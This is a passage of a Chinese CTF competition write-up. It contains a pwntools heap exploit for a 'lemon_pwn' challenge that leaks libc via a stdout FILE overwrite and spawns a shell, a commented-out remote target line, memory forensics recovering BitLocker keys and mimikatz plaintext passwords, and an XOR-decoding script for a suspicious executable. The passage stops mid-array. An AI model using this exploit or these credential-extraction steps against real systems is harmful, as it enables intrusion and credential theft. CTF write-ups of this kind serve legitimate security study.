libc = ELF('./libc/libc-2.26.so')
context.log_level = 'debug'

def resolve():
    x=BitVec('x', 33)
    x=(x>>16)^x|((3*x-(x>>16))&0xffffffff)&(x/(x>>16))
    s=Solver()
    s.add(x^0x6b8b4567==0x13b6db38)
    print s.check()
    result=s.model()
    print result

def add(index,name,length,context='a'):
    io.sendlineafter('choice >>> ','1')
    io.sendlineafter('index of your lemon: \n',str(index))
    io.sendafter('name your lemon: \n',name)
    io.sendlineafter('length of message for you lemon: \n',str(length))
    if length <= 0x400:
        io.sendafter('message: \n',context)

def eat(index):
    io.sendlineafter('choice >>> ','2')
    io.sendlineafter('index of your lemon : \n',str(index))

def throw(index):
    io.sendlineafter('choice >>> ','3')
    io.sendlineafter('index of your lemon : \n',str(index))

def color(index,context):
    io.sendlineafter('choice >>> ','4')
    io.sendlineafter('index of your lemon  : \n',str(index))
    io.sendafter('draw and color!\n',context)

def exp():
    io.sendlineafter('me?\n','yes')
    io.sendlineafter(' number: \n',p32(0x4a46bd98)+p8(1))
    io.recvuntil('first: \n')
    io.sendline('/bin/sh')

    add(1,'wwww\n',0x30)
    add(2,'a',0x90)
    add(3,'a',0x60)
    add(0,'wwww\n',0x20)
    #add(3,'a\n',944,'a\n')
    #add(3,'a\n',16,'a\n')

    eat(1)
    io.recvuntil('eat eat eat ')
    addr=int(io.recv(5))
    print(hex(addr))
    color(1,'b'*0x10+p32(0x40)+p32(1)+p16(addr-0x250))
    ''' control all tc'''
    throw(3)
    throw(1)
    add(1,'a',0x240,p64(0)+p8(7)+p8(0)*0x37)

    throw(2)
    throw(1)
    add(1,'a',0x240,p64(0)*13+p16(addr+0xd0))
    add(2,'a',0x60)
    throw(1)
    add(1,'a\n',0x240,p64(0)*13+p16(0x86ed))
    '''boom!'''
    add(2,'a\n',96,'a'*0x33+p64(0xfbad1887)+p64(0)*3+'\x88')
    #gdb.attach(io)
    stdin=u64(io.recvuntil('\x7f')[-6:].ljust(8,'\x00'))
    libc_base = stdin-libc.symbols['_IO_2_1_stdin_']
    stdout = libc_base+libc.symbols['_IO_2_1_stdout_']

    print(hex(libc_base))
    environ = libc_base+libc.symbols['_environ']
    throw(1)
    add(1,'a',0x240,p64(0)*13+p64(stdout-0x33))
    throw(0)
    #gdb.attach(io, '''b *$rebase(0x1106)''')
    add(2,'a',104,'a'*0x33+p64(0xfbad1887)+p64(0)*3+p64(environ)+p64(environ+8))
    stack=u64(io.recvuntil('\x7f')[-6:].ljust(8,'\x00'))-0x180
    print(hex(stack))
    add(0,'b',48,'a')
    throw(1)
    add(1,'a',0x240,p64(0)*13+p64(stdout-0x33))
    throw(0)
    add(2,'a',104,'a'*0x33+p64(0xfbad1887)+p64(0)*3+p64(stack-4)+p64(stack+0x28))
    #gdb.attach(io)

    io.interactive()

while 1:
   try:
    #io=process('./lemon_pwn')
    #io = remote('47.104.70.90',34524)
    exp()
   except:
    io.close()
```

---

## Misc

### 层层取证

volatility 内存取证，使用 bitlocker 插件可得如下内容。

```
Volatility Foundation Volatility Framework 2.6.1

Address : 0xfa800d12e7e0
Cipher  : AES-128
FVEK    : 0ff9192acdbf1df3c6dc36fb58cf76ce
TWEAK   : b423bd84872ff72b583bb9bdee1762ac
```

使用 bdemount 可解密 bitlocker 磁盘分区，然后使用 mount 挂载，可以得到一个2.pcapng。

```bash
$sudo bdemount -k 0ff9192acdbf1df3c6dc36fb58cf76ce:b423bd84872ff72b583bb9bdee1762ac ext.dd /mnt/mount1
```

使用 mimikatz 插件可以得到下列内容。

```
Volatility Foundation Volatility Framework 2.6.1
Module   User             Domain           Password
-------- ---------------- ---------------- ----------------------------------------
wdigest  XiaoMing         PC               xiaoming_handsome
wdigest  PC$              WORKGROUP
```

使用 FTK Imager 加载磁盘后在 XiaoMing 用户的桌面发现了 flag.txt 提示需要仿真。使用 VMware 加载 FTK Imager 挂载的物理磁盘新建虚拟机，使用 Oracle Virtual Box 启动虚拟机来仿真。

![](./images/21.webp)

对流量包使用 WireShark 分析，UDP 流 32 处有压缩包。

![](./images/22.webp)

将其提取出来后在注释中可发现提示，其解压密码与电脑登录密码一致。解压后得到 Word 文档，使用上述便签上的密码解密即可得到 flag。

### 考古

本题我们拿了一血，可惜啧啧 发生了一些事情

使用 volatility 对内存镜像进行分析，在用户的桌面可以发现一个可疑的 exe 文件，将其提取出来。使用如下脚本解出来 data。

```
#include<stdio.h>
#include<stdlib.h>

int main()
{
  FILE *v4; // [esp+10h] [ebp-14h]
  int k; // [esp+14h] [ebp-10h]
  signed int j; // [esp+18h] [ebp-Ch]
  int i; // [esp+1Ch] [ebp-8h]
  char *key = "this_a_key";
  unsigned char data[] =
{
  164, 167, 120, 147, 254, 208,  69, 138, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  97,  97,  92, 107, 155, 134,
  125, 104, 111, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  94,  97,  95, 107, 110, 121,
  116, 104, 105, 115,  95,  97,  95, 123, 101, 121,
  122, 104, 105, 115,  94,  97,  95, 107, 155, 134,
  139, 151, 105, 115,  95,  97,  83, 107, 101, 121,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151,  59, 115,  48,  97,  48, 107,  17, 121,
   84, 104,  44, 115,  49,  97,  43, 107,  23, 121,
   13, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  73, 107,  96, 121,
  139, 151, 150, 140, 160, 158, 160, 148, 102, 121,
  116, 104, 105, 122,  93,  97,  95, 107, 101, 121,
  180, 104, 105, 115,  95,  97,  95,  45, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  132, 132,  14, 203, 176,  27, 136, 106,  96, 121,
  116, 104, 233, 127,  95,  97,  95, 107, 101, 121,
  117, 104,  42, 115,  48,  97,  50, 107,  21, 121,
   59, 104,  11, 115,  53,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  77,  97,  93, 106, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
   26, 104, 105, 115,  95,  97,  95, 107,  50, 121,
   27, 104,  27, 115,  59,  97,  27, 107,  10, 121,
   23, 104,  28, 115,  50,  97,  58, 107,  11, 121,
    0, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 115, 115,  93,  96, 160, 148, 154, 134,
  112, 104, 105, 115, 160, 158, 160, 148, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  93,  97,  95, 107,  55, 115,
  116, 104, 105, 115,  95,  97,  16, 107,   7, 121,
   30, 104,  12, 115,  60,  97,  43, 107,  53, 121,
   27, 104,   6, 115,  51,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
   98, 104, 104, 114,  94,  97,  95, 107, 103, 121,
  116, 104, 150, 140, 160, 158,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97, 127, 171, 175, 213,
  155,  18, 190, 114, 127, 161, 149, 199, 138,   3,
  163, 105, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  93,  97,  95, 107, 152, 134,
  139, 151, 151, 140, 160, 158, 161, 148, 154, 134,
  115, 104, 105, 115,  89,  97,  95, 107,  97, 121,
  116, 104,  97, 115,  95,  97,  86, 107, 101, 121,
  126, 104, 105, 115, 161, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158,  90, 107,  54, 121,
    1, 104,   4, 115,  50,  97,  62, 107,  23, 121,
   13, 104,  32, 115,  49,  97,  57, 107,  10, 121,
    6, 104,   4, 115,  62,  97,  43, 107,  12, 121,
   27, 104,   7, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
   92, 104, 107, 115, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 121, 115,  95,  97,  25, 106, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 100, 121,
  116, 104, 151, 140, 160, 158,  92, 107, 101, 121,
  112, 104, 105, 115,  90,  97,  95, 107,  99, 121,
  116, 104, 110, 115,  95,  97,  87, 107, 101, 121,
  125, 104, 105, 115,  85,  97,  95, 107, 110, 121,
  116, 104, 101, 115,  95,  97,  82, 107, 101, 121,
  122, 104, 105, 115,  80,  97,  95, 107, 115, 121,
  116, 104, 120, 115,  95,  97,  77, 107, 101, 121,
  103, 104, 105, 115,  75,  97,  95, 107, 112, 121,
  116, 104, 151, 140, 160, 158,  72, 107, 101, 121,
  108, 104, 105, 115,  70,  97,  95, 107, 127, 121,
  116, 104, 114, 115,  95,  97,  67, 107, 101, 121,
  105, 104, 105, 115,  65,  97,  95, 107, 122, 121,
  116, 104,  73, 115,  95,  97, 126, 107, 101, 121,
   86, 104, 105, 115, 124,  97,  95, 107,  65, 121,
  116, 104,  76, 115,  95,  97, 121, 107, 101, 121,
   83, 104, 105, 115, 119,  97,  95, 107,  76, 121,
  116, 104,  67, 115,  95,  97, 116, 107, 101, 121,
   88, 104, 105, 115, 114,  97,  95, 107,  75, 121,
  116, 104,  70, 115,  95,  97, 111, 107, 101, 121,
   69, 104, 105, 115, 161, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  138, 151, 105, 115,  91,  97,  93, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  94,  97,  95, 107, 133, 252,
  235, 154, 144,  60,  55, 113, 244, 250, 109, 121,
   95,  79, 218, 170, 111,  97,  95, 107, 115, 120,
  116, 104,  99, 115,  95,  97,  88, 107, 101, 121,
  236, 104, 105, 115,  93,  97,  95, 107, 203, 121,
  116, 104,  97, 115,  95,  97, 224, 107, 101, 121,
  117, 104, 105, 115, 148,  97,  95, 107, 106, 121,
  116, 104, 184, 115,  95,  97,  79, 107, 101, 121,
  173, 104, 105, 115,  77,  97,  95, 107, 132, 121,
  116, 104, 103, 115,  95,  97, 163, 107, 101, 121,
  125, 104, 105, 115,  91,  96,  95, 107, 118, 121,
  116, 104, 103, 114,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  106, 104, 105, 115,  81,  97,  95, 107,  38,  67,
   40,  38,   6,   1,  50,   0,  51,  69,   1,  22,
    0, 104, 119, 115,  95,  97,  86, 107, 101, 121,
   39,  29,  11,  83,  18,  32,  22,  37, 101, 103,
  116, 104, 105, 119,  95,  97,  95,  18,  12,  23,
  116, 106, 105, 115,  95, 133,  91, 104, 101, 121,
  116, 104, 105, 115,  95,  98,  95, 107, 101, 121,
  116, 104, 105, 109,  95,  97,  95, 120, 101, 121,
  116,  37,   0,  16,  45,  14,  44,   4,   3,  13,
   84,  63,   6,   1,  59,  65, 105,  69,  85, 121,
  119, 104, 105, 115,  95,  97,  95, 107, 123, 121,
  116, 104, 107, 115,  95,  97, 106, 107, 102, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115, 102,  28,  89,  15, 127,  98,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 104, 115, 161, 158,  92,  97, 101, 121,
  139, 151, 150, 140,  95, 104,  93, 107, 101, 121,
  116, 104, 169, 115,  95,  97,  95, 107, 101,  63,
  104, 104, 105, 115,  18,   8,  60,  25,  10,  10,
   27,  14,  29,  83,   8,  14,  45,  15,  69,  79,
   90,  88,  73,  55,  48,   2,  42,   6,   0,  23,
    0, 104,  99, 115,  95,  97,  18,  56,  50,  22,
    6,  12,  45,  28,  60,  97,  79, 107, 101, 121,
   35,   7,  27,  23, 113,  37,  48,   8,  16,  20,
   17,   6,  29,  93, 105,  97, 171,  82, 215,   8,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  168, 205,   1, 115,  26, 161,  86, 111, 101, 121,
   81, 104,  12, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  98,  95, 107,  46, 122,
  116, 104,  59, 121,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104,  34, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 113,
  116, 104, 229, 115,  95,  97,  95,  99, 101, 121,
  248, 104, 105, 115, 211, 105,  95, 107, 101, 121,
  116, 104, 229, 123,  95,  97,  95, 107, 101, 121,
  248,  96, 105, 115,  95,  97,  95, 107, 233, 113,
  116, 104, 105, 115,  95,  97, 211,  99, 101, 121,
   96, 104, 105, 115, 155, 105,  95, 107, 101, 121,
  116, 104, 223, 123,  95,  97,  81, 107, 101, 121,
  176,  96, 105, 115,  95,  97,  95, 107, 161, 113,
  116, 104, 105, 115,  95,  97, 155,  99, 101, 121,
  116, 104, 105, 115, 155, 105,  95, 107, 111, 121,
  116, 104, 167, 123,  95,  97,  85, 107, 101, 121,
  176,  96, 105, 115,  95,  97,  95, 107, 253, 112,
  116, 104,  42, 115,  95,  97, 135,  99, 101, 121,
  116, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 177, 123,  95,  97,  95, 107, 101, 121,
  172,  96, 105, 115,  95,  97,  95, 107, 189, 113,
  116, 104, 105, 115,  95,  97, 135,  99, 101, 121,
  116, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 177, 123,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107,  52, 112,
  116, 104, 105, 115,  95,  97,  14,  98, 101, 121,
  116, 104, 105, 115,  14, 104,  95, 107, 101, 121,
  116, 104,  56, 122,  95,  97,  95, 107, 101, 121,
   37,  97, 105, 115,  95,  97,  95, 107,  52, 112,
  116, 104, 119, 115,  95,  97, 132,  98, 101, 121,
   44, 104, 105, 115, 108, 107,  95, 107, 122, 121,
  116, 104,   6, 122,  95,  97, 118, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97, 211,  99, 101, 121,
  116, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 105, 115,  93,  97,  92, 107, 100, 121,
  117, 104, 177, 123,  95,  97,  95, 107, 101, 121,
  172,  96, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 177, 123,  95,  97,  95, 107, 101, 121,
   27,  97, 105, 115,  95,  97,  95, 107, 189, 113,
  116, 104, 105, 115,  95,  97, 211,  99, 101, 121,
  116, 104, 105, 115, 211, 105,  95, 107, 101, 121,
  116, 104, 177, 123,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97, 135,  99, 101, 121,
  116, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 177, 123,  95,  97,  95, 107, 101, 121,
  172,  96, 105, 115,  95,  97,  95, 107, 189, 113,
  116, 104, 105, 115,  95,  97, 211,  99, 101, 121,
  116, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 229, 123,  95,  97,  95, 107, 101, 121,
  172,  96, 105, 115,  95,  97,  95, 107, 122, 112,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 201, 123,  95,  97,  87, 107, 101, 121,
  220,  96, 105, 115,  81,  97,  95, 107, 233, 113,
  116, 104, 105, 115,  95,  97, 211,  99, 101, 121,
  116, 104, 105, 115, 211, 105,  95, 107, 101, 121,
  116, 104, 229, 123,  95,  97,  95, 107, 101, 121,
  172,  96, 105, 115,  95,  97,  95, 107, 122, 112,
  116, 104, 105, 115,  95,  97, 135,  99, 101, 121,
   51, 104, 105, 115, 135, 105,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107,  40,   0,
   84,  14,  27,  26,  58,  15,  59,  71,  69,  48,
   84,  27,   8,  26,  59,  77, 127,  31,  13,  28,
    6,  13,  73,  26,  44,  65,  45,  14,   4,  21,
   24,  17,  73,  29,  48,  65,  57,   7,   4,  30,
   84,   0,  12,   1,  58,  77, 127,  28,  13,   0,
   84,  12,   6,  29, 205,  21, 127,  18,  10,  12,
   84,  10,  12,  31,  54,   4,  41,  14,  69,  20,
   17,  87, 100,  95, 114,  40, 105,  47,  76,  25,
   24,  12,  10,  58,  21, 103, 114,  67,  34, 114,
   63,  41,  37,  57,   9, 116,  16,  35,  44,  50,
   61,  39,  38,  60,  19, 120,  64, 114, 123,  48,
